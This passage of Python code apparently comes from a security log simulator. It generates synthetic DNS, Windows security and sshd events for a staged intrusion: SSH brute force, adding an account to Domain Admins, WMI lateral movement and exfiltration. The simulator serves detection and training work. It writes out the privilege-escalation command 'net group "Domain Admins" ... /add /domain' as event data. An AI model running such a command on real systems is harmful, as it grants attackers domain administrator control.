            events.append(SimEvent(t, host, site, "dns", raw, None, internal_ip(host), ip, fields={
                "time": hms(t, site), "host": host, "query": q, "qtype": "TXT"}))
        return Batch("", "", ts, events[0].raw, events, ext_ip=ip, direction="outbound",
                     target_site=site, target_host=host)

    def _priv_group_events(self, rng, ts, site, dc, user, target):
        cmd = f'net group "Domain Admins" {target} /add /domain'
        raw = (f"{iso(ts)} host={dc} EventID=4728 MemberName={target} Group=\"Domain Admins\" "
               f"SubjectUser=CORP\\{user}")
        return SimEvent(ts, dc, site, "windows-security", raw, user, fields={
            "time": hms(ts, site), "host": dc, "process": "net.exe", "cmdline": cmd,
            "user": f"CORP\\{user}", "event_id": "4728", "target_user": target})

    def _priv_group(self, rng, ts):
        site = self._site(rng)
        dc = self._host(rng, site, "dc")
        user = f"adm_{self._user(rng, site)}"
        target = rng.choice(("svc_sync2", "helpdesk_tmp", "backup_admin", self._user(rng, site)))
        ev = self._priv_group_events(rng, ts, site, dc, user, target)
        return Batch("", "", ts, ev.raw, [ev], target_site=site, target_host=dc)

    def _kill_chain(self, rng, ts):
        site = self._site(rng, require="finance")
        ip = self._ext_ip(rng)
        bastion = self._host(rng, site, "linux")
        dc = self._host(rng, site, "dc")
        fin = self._host(rng, site, "finance")
        victim = rng.choice(("deploy", "root"))
        t_exfil = ts
        t_lat = t_exfil - rng.uniform(1200, 3600)
        t_priv = t_lat - rng.uniform(300, 900)
        t_bf = t_priv - rng.uniform(480, 1200)
        events = self._ssh_bruteforce_events(rng, t_bf, site, bastion, ip, [victim], rng.randint(8, 16))
        t_ok = t_bf + rng.uniform(20, 90)
        raw_ok = (f"{syslog_stamp(t_ok, site)} {bastion} sshd[{rng.randint(1000, 65000)}]: Accepted password "
                  f"for {victim} from {ip} port {rng.randint(32768, 60999)} ssh2")
        events.append(SimEvent(t_ok, bastion, site, "sshd", raw_ok, victim, ip, fields={
            "time": hms(t_ok, site), "user": victim, "src_ip": ip, "action": "SSH login",
            "result": "Success", "host": bastion}))
        admin = f"adm_{self._user(rng, site)}"
        events.append(self._priv_group_events(rng, t_priv, site, dc, admin, "svc_sync2"))
        events.append(self._lateral_events(rng, t_lat, site, dc, fin, "svc_sync2", "WMI"))
        events += self._exfil_events(rng, t_exfil, site, fin, "svc_sync2", ip, staged=True)
        events.sort(key=lambda e: e.ts)
        return Batch("", "", t_exfil, events[0].raw, events, ext_ip=ip, direction="inbound",
                     target_site=site, target_host=fin)
